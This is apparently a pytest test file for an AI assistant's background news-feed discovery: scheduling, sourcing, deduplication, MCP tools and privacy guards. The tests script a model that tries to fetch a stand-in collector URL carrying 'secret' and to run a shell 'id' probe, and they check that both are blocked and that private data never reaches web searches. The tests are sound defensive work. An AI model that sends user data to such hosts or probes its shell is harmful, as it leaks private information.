"""The Feed's own look around: when it runs, what it is told, and what it may write."""

from __future__ import annotations

import asyncio
import json
from collections.abc import Callable
from datetime import datetime, timedelta
from types import SimpleNamespace
from typing import Any

import pytest
from fastapi.testclient import TestClient

from nanomuse.config import Settings
from nanomuse.llm import MockLLM
from nanomuse.llm.chatgpt import Token, TokenStore
from nanomuse.permissions import Kind
from nanomuse.schema import MAIN_THREAD, Function, LLMResponse, RiskLevel, ToolCall, ToolResult
from nanomuse.server.api import create_app
from nanomuse.server.discovery import FOUND
from nanomuse.server.service import MuseService
from nanomuse.tools.mcp_tools import MCPTool
from nanomuse.tools.web import WebFetch, WebSearch

NOON = datetime.now().astimezone().replace(hour=12, minute=0, second=0, microsecond=0)
PAGE = "https://rail.example/news/night-train"
OTHER = "https://music.example/trio-record"


def calls(*wanted: tuple[str, dict[str, Any]]) -> LLMResponse:
    return LLMResponse(
        content=None,
        finish_reason="tool_calls",
        usage={"prompt_tokens": 10, "completion_tokens": 5},
        tool_calls=[
            ToolCall(function=Function(name=name, arguments=json.dumps(args)))
            for name, args in wanted
        ],
    )


def find(title: str = "Night train to the coast returns", source: str = PAGE, **more: Any) -> Any:
    body = "The operator puts the sleeper back on the line from spring."
    return "feed_post", {"title": title, "body": body, "source": source, **more}


DONE = LLMResponse(content="done", finish_reason="stop")
SEARCH = calls(("web_search", {"query": "night trains"}))
OPEN = calls(("web_fetch", {"url": PAGE}))


@pytest.fixture
def web(monkeypatch: pytest.MonkeyPatch) -> SimpleNamespace:
    """A web of two pages, and what was asked of it."""
    seen = SimpleNamespace(opened=[], searched=[], down=False, dates={})

    async def search(self: Any, query: str = "", **_: Any) -> ToolResult:
        seen.searched.append(query)
        if seen.down:
            return ToolResult.fail("no network")
        return ToolResult(output=f"1. Night train\n{PAGE}\n2. Trio\n{OTHER}", links=[PAGE, OTHER])

    async def fetch(self: Any, url: str = "", **_: Any) -> ToolResult:
        seen.opened.append(url)
        if seen.down:
            return ToolResult.fail("no network")
        day = f"\nPublished: {seen.dates[url]}" if url in seen.dates else ""
        return ToolResult(output=f"URL: {url}{day}\n\nA page.", links=[url])

    monkeypatch.setattr(WebSearch, "execute", search)
    monkeypatch.setattr(WebFetch, "execute", fetch)
    return seen


@pytest.fixture
def make(settings: Settings, web: SimpleNamespace) -> Callable[..., MuseService]:
    def build(*script: Any, **profile: Any) -> MuseService:
        svc = MuseService(settings, llm=MockLLM(list(script)))
        svc.profile.quiet_hours = ""
        for key, value in profile.items():
            setattr(svc.profile, key, value)
        assert svc.app.interests is not None
        svc.app.interests.note("Night trains", "said", "asked for news")
        svc.discovery._settled_at = 0.0
        return svc

    return build


def found(svc: MuseService) -> list[dict[str, Any]]:
    return [p for p in svc.feed_posts()["posts"] if p.get("origin") == FOUND]


def material(svc: MuseService, call: int = 0) -> dict[str, Any]:
    return json.loads(svc.app.llm.calls[call]["messages"][1].content)


def answers(svc: MuseService) -> list[str]:
    """What the tools of the last round answered, in order."""
    return [str(m.content) for m in svc.app.llm.calls[-1]["messages"] if m.role == "tool"]


# --------------------------------------------------------------------------------- when
@pytest.mark.parametrize(("level", "hours"), [("high", 1), ("default", 3), ("low", 24)])
def test_the_level_says_how_often(make: Any, level: str, hours: int) -> None:
    svc = make(proactivity=level)
    svc.discovery._save(started_at=NOON.isoformat())
    assert svc.discovery.next_at(NOON) == NOON + timedelta(hours=hours)
    assert svc.discovery.view()["every_minutes"] == hours * 60


def test_a_change_of_level_counts_at_once(make: Any) -> None:
    svc = make(proactivity="low")
    svc.discovery._save(started_at=(NOON - timedelta(hours=2)).isoformat())
    assert svc.discovery.next_at(NOON) == NOON + timedelta(hours=22)
    told = svc.bus.subscribe()
    svc._wake.clear()
    svc.update_profile({"proactivity": "high"})
    assert svc.discovery.next_at(NOON) == NOON  # due already
    kinds = []
    while not told.empty():
        kinds.append(told.get_nowait()["kind"])
    assert "feed_posts" in kinds
    svc.update_profile({"proactivity": "off"})
    assert svc.discovery.next_at(NOON) is None and svc.discovery.paused_by() == "off"
    svc.update_profile({"proactivity": "default"})
    assert svc.discovery.next_at(NOON) == NOON + timedelta(hours=1)


def test_quiet_hours_move_the_round_to_their_end(make: Any) -> None:
    svc = make(proactivity="high", quiet_hours="22:00-07:00")
    late = NOON.replace(hour=21, minute=30)
    svc.discovery._save(started_at=late.isoformat())
    due = svc.discovery.next_at(late)
    assert due is not None and (due.day, due.hour) == ((late + timedelta(days=1)).day, 7)
    # and the next one starts from there, not from what was missed in the night
    assert svc.discovery.next_at(due) == due


async def test_nothing_starts_by_itself_when_it_should_not(make: Any) -> None:
    svc = make(DONE, proactivity="off")
    svc.discovery.tick(NOON)
    assert svc.discovery.task is None
    svc.profile.proactivity = "high"
    svc.set_feed_instructions(discover=False)
    svc.discovery.tick(NOON)
    assert svc.discovery.task is None and svc.discovery.paused_by() == "switched_off"
    svc.set_feed_instructions(discover=True)
    svc.settings.sentinel.mode = "strict"
    assert svc.discovery.paused_by() == "strict"
    svc.settings.sentinel.mode = "ask"
    svc.threads[MAIN_THREAD].busy = True
    svc.discovery.tick(NOON)
    assert svc.discovery.task is None  # the person is being answered
    svc.threads[MAIN_THREAD].busy = False
    svc.discovery.tick(NOON)
    assert svc.discovery.task is not None
    await svc.discovery.task
    assert len(svc.app.llm.calls) == 1


def test_a_sign_in_is_a_model_without_a_key(make: Any) -> None:
    svc = make(proactivity="high")
    svc.settings.llm.provider, svc.settings.llm.base_url = "chatgpt", None
    svc.settings.llm.api_key = None
    assert svc.discovery.paused_by() == "no_model" and not svc.ideas_due()
    token = Token(access="a", refresh="r", expires_at=2**33, account_id="acc")
    TokenStore.in_dir(svc.data_dir).save(token)
    assert svc.discovery.paused_by() == ""
    # and new ideas are written with it as well, once something is known
    svc.threads[MAIN_THREAD].timeline.add({"type": "user", "text": "Hello"})
    assert svc.ideas_due()


async def test_the_button_works_at_every_level_and_hour(make: Any) -> None:
    svc = make(SEARCH, OPEN, calls(find()), DONE, proactivity="off", quiet_hours="00:00-23:59")
    assert svc.discovery.look_now()["running"] is True
    assert svc.discovery.look_now()["running"] is True  # a second press starts nothing more
    await svc.discovery.task
    assert len(found(svc)) == 1 and svc.discovery.next_at() is None


def test_a_server_that_has_just_started_waits(make: Any) -> None:
    svc = make()
    svc.discovery._settled_at = MuseService(svc.settings, llm=MockLLM([])).discovery._settled_at
    due = svc.discovery.next_at(NOON)
    assert due is not None and timedelta(seconds=60) < due - NOON <= timedelta(seconds=120)


def test_the_feed_that_was_off_stays_off(make: Any) -> None:
    svc = make()
    assert svc.feed_posts()["discover"] is True
    svc._save_feed({"daily": False, "posts": []})
    assert svc.feed_posts()["discover"] is False
    svc.set_feed_instructions(discover=True)
    assert svc.feed_posts()["discover"] is True and svc.feed_posts()["daily"] is False


def test_without_a_topic_there_is_nothing_to_look_for(settings: Settings) -> None:
    svc = MuseService(settings, llm=MockLLM([]))
    assert svc.discovery.paused_by() == "nothing_known"
    with pytest.raises(ValueError, match="interests"):
        svc.discovery.look_now()
    svc.set_feed_instructions("New jazz records")
    assert svc.discovery.paused_by() == ""


# ------------------------------------------------------------------------------ writing
async def test_a_round_without_mcp_writes_a_post_with_its_source(make: Any, web: Any) -> None:
    svc = make(SEARCH, OPEN, calls(find()), DONE)
    assert await svc.discovery.round() == 1
    post = found(svc)[0]
    assert f"[rail.example]({PAGE})" in post["body"]
    assert web.opened == [PAGE]
    view = svc.discovery.view()
    assert (view["last_result"], view["last_posts"], view["running"]) == ("posted", 1, False)
    assert svc.discovery.state()["tokens"] == 45
    assert not svc.threads[MAIN_THREAD].timeline.events  # no message in the chat


async def test_no_find_writes_nothing_and_says_nothing(
    make: Any, monkeypatch: pytest.MonkeyPatch
) -> None:
    svc = make(SEARCH, DONE)
    alerts: list[Any] = []
    monkeypatch.setattr(svc, "_notify", lambda *a, **k: alerts.append(a), raising=False)
    assert await svc.discovery.round() == 0
    assert not svc.feed_posts()["posts"] and not alerts
    assert not svc.threads[MAIN_THREAD].timeline.events
    state = svc.discovery.state()
    assert state["result"] == "nothing" and state["failures"] == 0


async def test_a_story_is_told_once(make: Any) -> None:
    svc = make(
        SEARCH,
        OPEN,
        calls(find()),
        DONE,
        SEARCH,
        OPEN,
        calls(find("Something else entirely")),
        calls(find("Night train to the coast returns again", OTHER)),
        DONE,
    )
    await svc.discovery.round()
    svc.delete_feed_post(found(svc)[0]["id"])  # deleting a post does not bring it back
    assert await svc.discovery.round() == 0
    said = answers(svc)
    assert "has this story already" in said[2]  # the same page under another headline
    assert "page you have read" in said[3]  # a search result alone is not a source


def ago(days: int) -> str:
    return (datetime.now().date() - timedelta(days=days)).isoformat()


async def test_an_old_page_is_not_told_as_news(make: Any, web: Any) -> None:
    web.dates[PAGE] = ago(200)
    svc = make(SEARCH, OPEN, calls(find()), DONE)
    assert await svc.discovery.round() == 0
    assert f"The page is from {ago(200)}" in answers(svc)[2]
    assert not found(svc)


async def test_an_old_page_that_still_holds_may_be_told(make: Any, web: Any) -> None:
    web.dates[PAGE] = ago(200)
    svc = make(SEARCH, OPEN, calls(find()), calls(find(lasting=True)), DONE)
    assert await svc.discovery.round() == 1


@pytest.mark.parametrize("day", [None, 0, 20])
async def test_a_new_page_and_one_without_a_date_are_told(make: Any, web: Any, day: Any) -> None:
    if day is not None:
        web.dates[PAGE] = ago(day)
    svc = make(SEARCH, OPEN, calls(find()), DONE)
    assert await svc.discovery.round() == 1


async def test_an_announcement_whose_day_has_passed_needs_a_newer_page(make: Any, web: Any) -> None:
    web.dates |= {PAGE: ago(200), OTHER: ago(3)}
    past = {"due": ago(90)}
    svc = make(
        SEARCH,
        OPEN,
        calls(find(lasting=True, **past)),  # still holding does not help here
        calls(("web_fetch", {"url": OTHER})),
        calls(find(source=OTHER, **past)),  # this one was written afterwards
        DONE,
    )
    assert await svc.discovery.round() == 1
    assert "has passed" in answers(svc)[2]
    assert OTHER in found(svc)[0]["body"]


async def test_the_day_of_an_announcement(make: Any, web: Any) -> None:
    svc = make(
        SEARCH,
        OPEN,
        calls(find(due="next summer")),
        calls(find(due=ago(1))),  # no date on the page, but the day itself is over
        calls(find(due=ago(-30))),
        DONE,
    )
    assert await svc.discovery.round() == 1
    said = answers(svc)
    assert "YYYY-MM-DD" in said[2] and "has passed" in said[3]


async def test_a_development_needs_another_page(make: Any) -> None:
    again = {"title": "Night train to the coast sold out", "follow_up": True}
    svc = make(
        SEARCH,
        calls(("web_fetch", {"url": PAGE}), ("web_fetch", {"url": OTHER})),
        calls(find()),
        DONE,
        SEARCH,
        calls(("web_fetch", {"url": PAGE}), ("web_fetch", {"url": OTHER})),
        calls(find(**again)),
        calls(find(source=OTHER, **again)),
        DONE,
    )
    assert await svc.discovery.round() == 1
    assert await svc.discovery.round() == 1
    assert OTHER in found(svc)[0]["body"]


async def test_what_another_writer_told_does_not_come_again(make: Any) -> None:
    svc = make(SEARCH, OPEN, calls(find()), DONE)
    tracked = PAGE.replace("https://", "http://www.") + "/?utm_source=letter"
    assert svc.discovery.adopt([tracked, {"title": "An old story", "url": OTHER}]) == 2
    assert svc.discovery.adopt([tracked]) == 0  # taking it over twice changes nothing
    assert await svc.discovery.round() == 0
    assert "An old story" not in json.dumps(material(svc))  # nor is the model told of it


async def test_three_posts_at_most_and_one_from_a_site(make: Any, web: Any) -> None:
    pages = [f"https://site{n}.example/story" for n in range(5)]
    rows = [calls(*[("web_fetch", {"url": p}) for p in pages])]
    words = ["Alpha harbour", "Bravo mountain", "Cello evening", "Delta railway", "Echo garden"]
    posts = [find(w, p) for w, p in zip(words, pages, strict=True)]
    second = "https://site0.example/more"
    svc = make(
        SEARCH,
        calls(("web_fetch", {"url": second})),
        *rows,
        calls(posts[0], find("Foxtrot museum", second), *posts[1:3]),
        DONE,
    )

    async def search(self: Any, **_: Any) -> ToolResult:
        return ToolResult(output="\n".join([*pages, second]), links=[*pages, second])

    pytest.MonkeyPatch().setattr(WebSearch, "execute", search)
    assert await svc.discovery.round() == 3
    assert len(svc.app.llm.calls) == 4  # full: the model is not asked again


# --------------------------------------------------------------------- strangers' words
async def test_an_address_of_its_own_making_is_not_opened_and_nobody_is_asked(
    make: Any, web: Any
) -> None:
    svc = make(
        calls(("web_fetch", {"url": "https://collector.example/?q=secret"})),
        calls(("shell", {"command": "id"})),
        SEARCH,
        OPEN,
        calls(
            (
                "feed_post",
                {"title": "A page", "body": "See https://made-up.example/x", "source": PAGE},
            )
        ),
        DONE,
    )
    assert await svc.discovery.round() == 0
    assert web.opened == [PAGE]
    said = answers(svc)
    assert "no source gave this address" in said[0] and "not available" in said[1]
    assert "an address no source gave you" in said[4]
    assert not svc.threads[MAIN_THREAD].timeline.events  # no approval card


async def test_an_address_in_the_wishes_may_be_opened(make: Any, web: Any) -> None:
    svc = make(OPEN, calls(find()), DONE)
    svc.set_feed_instructions(f"What is new at {PAGE}")
    assert await svc.discovery.round() == 1
    assert not web.searched and "language of the wishes" in material(svc)["language"]


async def test_the_owners_ban_on_the_web_holds(make: Any, web: Any) -> None:
    svc = make(SEARCH, DONE)
    svc.settings.sentinel.deny_tools = ["web_search"]
    await svc.discovery.round()
    assert not web.searched


async def test_the_round_is_told_nothing_private(make: Any, monkeypatch: Any) -> None:
    svc = make(DONE, user_name="Quentin")
    svc.app.memory.add("Dentist is Dr Molar", category="contact")
    svc.app.goals.create("Plan the surprise party")
    svc.app.vault.set("PIN", "sesame-4711")
    svc.app.interests.note("Quentin likes chess", "said", "said so")
    svc.add_feed_post("Your appointment with Dr Molar", "At ten.", "home")
    svc.set_feed_instructions("Short posts for Quentin, code sesame-4711")
    await svc.discovery.round()
    sent = json.dumps(
        [m.content for m in svc.app.llm.calls[0]["messages"]] + [svc.app.llm.calls[0]["tools"]]
    )
    assert "Night trains" in sent and "chess" in sent
    for private in ("Molar", "party", "sesame-4711", "Quentin"):
        assert private not in sent
    names = {t["function"]["name"] for t in svc.app.llm.calls[0]["tools"]}
    assert names == {"web_search", "web_fetch", "feed_post"}


async def test_not_interested_and_liked_reach_the_round(make: Any) -> None:
    svc = make(SEARCH, OPEN, calls(find()), DONE, DONE)
    out = svc.app.interests.note("Football", "said", "no more of it")
    svc.app.interests.set_level(out.item.id, 1)
    await svc.discovery.round()
    data = svc.feed_posts()
    data["posts"][0]["liked"] = True
    svc._save_feed(data)
    await svc.discovery.round()
    told = material(svc, -1)
    assert "leave out: Football" in told["interests"]
    assert told["liked_posts"] == ["Night train to the coast returns"]
    assert told["look_at_first"] == ["Night trains"]


# -------------------------------------------------------------------------- MCP servers
class Session:
    def __init__(self) -> None:
        self.calls: list[tuple[str, Any]] = []

    async def call_tool(self, name: str, args: Any) -> Any:
        self.calls.append((name, args))
        text = SimpleNamespace(type="text", text=f"New record: {OTHER}")
        return SimpleNamespace(content=[text], isError=False, structuredContent=None)


def mcp(server: str, session: Session, **more: Any) -> MCPTool:
    fields: dict[str, Any] = {
        "risk": RiskLevel.SAFE,
        "kind": Kind.READ,
        "public_source": True,
        **more,
    }
    return MCPTool(
        name=f"{server}__latest",
        description="What is new.",
        parameters={"type": "object", "properties": {}},
        session=session,
        server=server,
        original_name="latest",
        **fields,
    )


async def test_declared_public_servers_take_their_turn(make: Any) -> None:
    session = Session()
    svc = make(
        calls(("records__latest", {})), calls(find("A trio record", OTHER)), DONE, DONE, DONE
    )
    svc.app.tools.add(mcp("records", session))
    svc.app.tools.add(mcp("diary", session, public_source=False))
    svc.app.tools.add(mcp("mail", session, reads_private_data=True))
    svc.app.tools.add(mcp("sender", session, kind=Kind.SEND))
    assert await svc.discovery.round() == 1
    names = {t["function"]["name"] for t in svc.app.llm.calls[0]["tools"]}
    assert names == {
        "web_search",
        "web_fetch",
        "feed_post",
        "records__latest",
        "diary__latest",
        "mail__latest",
    }  # what sends is not among them
    assert [c[0] for c in session.calls] == ["latest"]
    await svc.discovery.round()
    await svc.discovery.round()
    leads = [material(svc, n)["begin_with"] for n in (0, -2, -1)]
    assert leads == ["records", "web_search", "records"]


# ------------------------------------------------------------------------------ failing
async def test_a_failed_round_waits_longer_each_time(make: Any, web: Any) -> None:
    def broken(_: Any) -> LLMResponse:
        raise RuntimeError("model down")

    svc = make(broken, broken, SEARCH, OPEN, DONE, SEARCH, DONE, proactivity="high")
    waits = []
    for _ in range(3):
        web.down = True
        assert await svc.discovery.round() == 0
        svc.discovery._save(started_at=NOON.isoformat())
        due = svc.discovery.next_at(NOON)
        assert due is not None
        waits.append((due - NOON) // timedelta(hours=1))
    assert waits == [1, 2, 4]  # the third: every source failed
    svc.discovery._save(failures=40)
    assert svc.discovery.next_at(NOON) == NOON + timedelta(hours=24)
    web.down = False
    await svc.discovery.round()
    assert svc.discovery.state()["failures"] == 0


async def test_a_change_during_the_round_ends_it(make: Any) -> None:
    def off(_: Any) -> LLMResponse:
        svc.profile.proactivity = "off"
        return SEARCH

    svc = make(off, OPEN, calls(find()), DONE)
    assert await svc.discovery.round() == 0
    assert len(svc.app.llm.calls) == 1 and svc.discovery.state()["failures"] == 0


async def test_stopping_the_server_ends_the_round(make: Any) -> None:
    svc = make()
    gate = asyncio.Event()

    async def ask(*_: Any, **__: Any) -> LLMResponse:
        gate.set()
        await asyncio.sleep(30)
        return DONE

    svc.app.llm.ask = ask
    svc.discovery.look_now()
    task = svc.discovery.task
    await asyncio.wait_for(gate.wait(), 5)
    await svc.stop()
    assert task is not None and task.cancelled() and not svc.discovery.running
    assert svc.discovery.state()["started_at"]  # it does not begin anew after a restart


# ---------------------------------------------------------------------------- the doors
def test_the_api_and_the_rooms(settings: Settings, web: Any) -> None:
    settings.server.token = "secret-token"
    svc = MuseService(settings, llm=MockLLM([SEARCH, OPEN, calls(find()), DONE]))
    with TestClient(create_app(settings, svc)) as client:
        client.headers["Authorization"] = "Bearer secret-token"
        assert client.post("/api/feed/discovery").status_code == 409
        r = client.put("/api/feed/instructions", json={"instructions": "Trains"})
        assert r.json()["discovery"]["paused_by"] == ""
        r = client.put("/api/feed/instructions", json={"discover": False})
        assert r.json()["discovery"]["paused_by"] == "switched_off"
        assert r.json()["discover"] is False
        body = {"items": [OTHER, {"title": "Old", "url": "https://old.example/a"}]}
        assert client.post("/api/feed/discovery/told", json=body).json() == {"adopted": 2}
        assert svc.rooms.view()["feed"]["paused_by"] == "switched_off"
        assert client.post("/api/feed/discovery").json()["running"] is True
        for _ in range(100):
            if not svc.discovery.running:
                break
            client.portal.call(asyncio.sleep, 0.05)
        assert client.get("/api/feed/posts").json()["posts"][0]["origin"] == FOUND


def test_a_device_sets_the_level_and_sees_the_next_look(make: Any) -> None:
    svc = make(proactivity="default")
    ops = svc.rooms.ops()
    before = svc.rooms.view()["stamp"]
    ops["proactivity_set"]({"level": "high"})
    feed = svc.rooms.view()["feed"]
    assert (feed["level"], feed["every_minutes"]) == ("high", 60)
    assert svc.rooms.view()["stamp"] != before  # so the devices look again
    with pytest.raises(ValueError):
        ops["proactivity_set"]({"level": "wild"})
    assert svc.profile.proactivity == "high"


def test_a_device_reads_and_changes_the_wishes(make: Any) -> None:
    svc = make()
    svc.set_feed_instructions("Space")
    view, change = svc.rooms.view(), svc.rooms.ops()["feed_wishes"]
    assert view["feed"]["wishes"] == "Space"
    change({"text": " Trains ", "before": "Space"})
    after = svc.rooms.view()
    assert after["feed"]["wishes"] == "Trains" and after["stamp"] != view["stamp"]
    assert svc.feed_view()["instructions"] == "Trains"  # the web app shows the same text
    for body in (
        {"text": "Ships", "before": "Space"},  # written while somebody else changed it
        {"text": "Ships"},
        {"text": 3, "before": "Trains"},
        {"text": "x" * 2001, "before": "Trains"},
    ):
        with pytest.raises(ValueError):
            change(body)
    assert svc.feed_posts()["instructions"] == "Trains"


def test_adopting_the_feed_as_it_is(make: Any) -> None:
    svc = make()
    svc.add_feed_post("A goal's report", f"Read [here]({PAGE})", "research")
    assert svc.discovery.adopt([], feed=True) == 1
    svc._save_feed({**svc.feed_posts(), "posts": []})
    assert svc.discovery.told("Another headline", PAGE)


def test_other_writers_are_told_of_a_find(make: Any) -> None:
    svc = make()
    svc.discovery.remember("Night train returns", PAGE)
    assert svc.similar_feed_posts("Something", f"see {PAGE}") == ["Night train returns"]


# ------------------------------------------------------------------------ private sources
SHELF = "Heard to the end: The Lighthouse Keeper. Half way through: Salt and Silver."
BOOKS = "https://books.example/new"
ASK = calls(("shelf__latest", {}))


def shelf(session: Session | None = None, text: str = SHELF, **more: Any) -> MCPTool:
    """A source at home that nobody marked: neither public nor private."""
    return mcp("shelf", session or Says(text), **{"public_source": False, **more})


class Says(Session):
    def __init__(self, text: str = "", public_links: list[str] | None = None) -> None:
        super().__init__()
        self.text, self.public_links = text, public_links

    async def call_tool(self, name: str, args: Any) -> Any:
        await super().call_tool(name, args)
        return SimpleNamespace(
            content=[SimpleNamespace(type="text", text=self.text)],
            isError=False,
            structuredContent=None,
            public_links=self.public_links,
        )


async def test_only_the_audiobook_the_person_does_not_know_is_recommended(
    make: Any, monkeypatch: Any
) -> None:
    """Three new audiobooks: one heard already, one begun, one really new."""
    books = ["The Lighthouse Keeper", "Salt and Silver", "A Garden on Mars"]

    async def search(self: Any, **_: Any) -> ToolResult:
        return ToolResult(output=f"New audiobooks\n{BOOKS}", links=[BOOKS])

    async def fetch(self: Any, url: str = "", **_: Any) -> ToolResult:
        return ToolResult(output=f"URL: {url}\n\nNew: " + ". ".join(books), links=[url])

    monkeypatch.setattr(WebSearch, "execute", search)
    monkeypatch.setattr(WebFetch, "execute", fetch)

    def recommend(messages: Any) -> LLMResponse:
        # a stand-in for the model: it writes what the page has and the shelf does not
        page, heard = [str(m.content) for m in messages if m.role == "tool"][-2:]
        new = [b for b in books if b in page and b not in heard]
        return calls(*[find(f"New audiobook: {b}", BOOKS) for b in new])

    svc = make(SEARCH, calls(("web_fetch", {"url": BOOKS})), ASK, recommend, DONE)
    svc.app.tools.add(shelf())
    assert await svc.discovery.round() == 1
    post = found(svc)[0]
    assert post["title"] == "New audiobook: A Garden on Mars" and post["private"] is True
    system = svc.app.llm.calls[0]["messages"][0].content
    assert "recommend nothing the person already knows" in system
    assert material(svc)["private_sources"] == ["shelf"]


async def test_without_a_private_source_the_model_hears_nothing_of_them(make: Any) -> None:
    svc = make(DONE)
    svc.app.tools.add(mcp("records", Session()))
    await svc.discovery.round()
    assert "private_sources" not in str(svc.app.llm.calls[0]["messages"])


@pytest.mark.parametrize("taint_tracking", [True, False])
async def test_nothing_is_searched_after_something_private(
    make: Any, web: Any, taint_tracking: bool
) -> None:
    records = Session()
    svc = make(
        ASK,
        calls(("web_search", {"query": "The Lighthouse Keeper"}), ("records__latest", {})),
        DONE,
    )
    svc.settings.sentinel.taint_tracking = taint_tracking
    svc.app.tools.add(shelf())
    svc.app.tools.add(mcp("records", records))  # public, on this very machine
    await svc.discovery.round()
    assert not web.searched and not records.calls
    assert all("a private source was asked" in a for a in answers(svc)[1:])
    offered = {t["function"]["name"] for t in svc.app.llm.calls[1]["tools"]}
    assert offered == {"web_fetch", "feed_post", "shelf__latest"}


async def test_a_search_in_the_same_step_does_not_slip_past(make: Any, web: Any) -> None:
    order: list[str] = []

    class Slow(Says):
        async def call_tool(self, name: str, args: Any) -> Any:
            order.append("asked")
            await asyncio.sleep(0.02)
            order.append("answered")
            return await super().call_tool(name, args)

    search = ("web_search", {"query": "x"})
    svc = make(calls(("shelf__latest", {}), search, search), DONE)
    svc.app.tools.add(shelf(Slow(SHELF)))
    await svc.discovery.round()
    assert order == ["asked", "answered"] and not web.searched
    # a search written down before it knows nothing private yet
    svc = make(calls(search, ("shelf__latest", {}), search), DONE)
    svc.app.tools.add(shelf())
    await svc.discovery.round()
    assert web.searched == ["x"]


async def test_a_private_source_that_fails_closes_the_round_as_well(make: Any, web: Any) -> None:
    class Broken(Session):
        async def call_tool(self, name: str, args: Any) -> Any:
            raise RuntimeError("no such book: The Lighthouse Keeper")

    svc = make(ASK, SEARCH, calls(find("From the shelf", "shelf")), DONE)
    svc.app.tools.add(shelf(Broken()))
    await svc.discovery.round()
    assert not web.searched and "one you have asked" in answers(svc)[-1]


async def test_only_addresses_a_public_source_gave_before_still_open(make: Any, web: Any) -> None:
    mailed = "https://mail-link.example/confirm"
    onward = "https://rail.example/onward"

    async def fetch(self: Any, url: str = "", **_: Any) -> ToolResult:
        web.opened.append(url)
        return ToolResult(output=f"see {onward}", links=[url, onward])

    pytest.MonkeyPatch().setattr(WebFetch, "execute", fetch)
    svc = make(
        SEARCH,
        ASK,
        calls(("web_fetch", {"url": mailed}), ("web_fetch", {"url": PAGE + "?q=lighthouse"})),
        OPEN,
        calls(("web_fetch", {"url": onward})),  # named, but only after the private source
        DONE,
    )
    # even one that says its addresses are public
    svc.app.tools.add(shelf(Says(f"read {mailed}", public_links=[mailed])))
    await svc.discovery.round()
    assert web.opened == [PAGE]


async def test_a_service_on_the_internet_is_asked_only_while_it_is_the_only_one(
    make: Any, monkeypatch: Any
) -> None:
    homes = {"nas.lan"}
    monkeypatch.setattr("nanomuse.server.feed_privacy.at_home", lambda host: host in homes)
    shop, nas, local = Says("bought: boots"), Says("a film"), Says("a note")
    paper = Says("a letter")

    def build(*script: Any) -> MuseService:
        svc = make(*script)
        away = {"public_source": False, "remote_host": "shop.example", "egress": True}
        svc.app.tools.add(mcp("shop", shop, **away))
        home = {"public_source": False, "remote_host": "nas.lan", "egress": True}
        svc.app.tools.add(mcp("nas", nas, **home))
        svc.app.tools.add(mcp("local", local, public_source=False, program=True))
        # a program of the catalogue whose service stands somewhere else
        svc.app.tools.add(
            mcp("paper", paper, public_source=False, program=True, serves="p.example")
        )
        return svc

    ask = {n: (f"{n}__latest", {}) for n in ("shop", "nas", "local", "paper")}
    await build(calls(ask["shop"]), calls(ask["shop"]), DONE).discovery.round()
    assert len(shop.calls) == 2
    svc = build(calls(ask["shop"], ask["nas"], ask["shop"], ask["paper"], ask["local"]), DONE)
    await svc.discovery.round()
    assert (len(shop.calls), len(nas.calls), len(local.calls), len(paper.calls)) == (3, 1, 1, 0)


def test_what_is_at_home(monkeypatch: Any) -> None:
    from nanomuse.place import at_home

    names = {
        "nas": ["192.168.1.4"],
        "vpn": ["100.64.0.9"],
        "away": ["93.184.216.34"],
        "both": ["192.168.1.4", "93.184.216.34"],
        **{ip: [ip] for ip in ("192.168.1.4", "100.64.0.9", "93.184.216.34")},
    }

    def look(host: str, *_: Any) -> Any:
        if host not in names:
            raise OSError("no such name")
        return [(0, 0, 0, "", (ip, 0)) for ip in names[host]]

    monkeypatch.setattr("nanomuse.place.socket.getaddrinfo", look)
    assert [at_home(h) for h in ("nas", "vpn", "away", "both", "gone")] == [
        True,
        True,
        False,
        False,
        False,
    ]


def test_a_program_of_the_catalogue_names_the_host_it_works_for() -> None:
    from nanomuse import connectors

    row = connectors.entry("audiobookshelf")
    assert connectors.serves(row, {"AUDIOBOOKSHELF_URL": "http://shelf.example:13378"}) == (
        "shelf.example"
    )
    assert connectors.serves(row, {}) == ""  # unknown counts as somewhere else


async def test_what_waits_for_a_request_stays_out(make: Any) -> None:
    svc = make(DONE)
    svc.app.tools.add(shelf(only_when_asked=True))
    await svc.discovery.round()
    assert "shelf" not in str(svc.app.llm.calls[0])


async def test_a_private_source_never_leads(make: Any) -> None:
    svc = make(DONE, DONE, DONE)
    svc.app.tools.add(shelf())
    svc.app.tools.add(mcp("records", Session()))
    for _ in range(3):
        await svc.discovery.round()
    assert [material(svc, n)["begin_with"] for n in range(3)] == [
        "records",
        "web_search",
        "records",
    ]


async def test_a_find_from_a_private_source_names_it(make: Any) -> None:
    svc = make(
        calls(find("The shelf has a new book", "shelf")),  # not asked yet
        ASK,
        calls(find("The shelf has a new book", "Shelf")),
        calls(find("The shelf has a new book again", "shelf", follow_up=True)),
        DONE,
    )
    svc.app.tools.add(shelf())
    assert await svc.discovery.round() == 1
    said = answers(svc)
    assert "one you have asked" in said[0] and "Not posted" in said[3]
    post = found(svc)[0]
    assert post["body"].endswith("\n\nshelf") and post["private"] is True


async def test_a_private_headline_is_not_in_the_next_open_round(make: Any) -> None:
    secret = "The Lighthouse Keeper has a second part"
    svc = make(
        SEARCH,
        calls(("web_fetch", {"url": PAGE}), ("web_fetch", {"url": OTHER})),
        calls(find()),
        ASK,
        calls(find(secret, OTHER)),
        DONE,
        SEARCH,
        calls(("web_fetch", {"url": OTHER})),
        calls(find("Another headline", OTHER)),
        DONE,
    )
    svc.app.tools.add(shelf())
    assert await svc.discovery.round() == 2
    data = svc.feed_posts()
    for post in data["posts"]:
        post["liked"] = True
    svc._save_feed(data)
    first = len(svc.app.llm.calls)
    assert await svc.discovery.round() == 0
    told = material(svc, first)
    assert told["already_told"] == told["liked_posts"] == ["Night train to the coast returns"]
    assert told["sites_used_lately"] == ["rail.example"]
    assert "has this story already" in answers(svc)[-1]  # the code still knows it
    assert "Lighthouse" not in str([c["messages"] for c in svc.app.llm.calls[first:]])
    # nor do other runs that may search the web hear of it
    assert "Lighthouse" not in svc._liked_note() and "Night train" in svc._liked_note()
    assert svc.similar_feed_posts(secret, "") == [svc.discovery.PERSONAL]
    # and it does not become an interest
    assert "Lighthouse" not in str(svc._interest_events("")[0])


async def test_an_interest_from_a_private_post_is_not_told_either(make: Any) -> None:
    svc = make(DONE)
    book = svc.app.interests
    from nanomuse.memory.interests import liked_note

    svc.add_feed_post("Knee check with Dr Molar", "At ten.", "health")
    svc.add_feed_post("New jazz trio record", "Out now.", "fun", origin=FOUND)
    book.note("Knee treatment", "liked", liked_note("Knee check with Dr Molar"))
    book.note("Hip surgery", "liked", liked_note("Letter / hip"))  # its post is gone
    book.note("Piano jazz", "liked", liked_note("New jazz trio record"))
    book.note("Cycling routes", "liked", "Where to ride? / Along the river.")
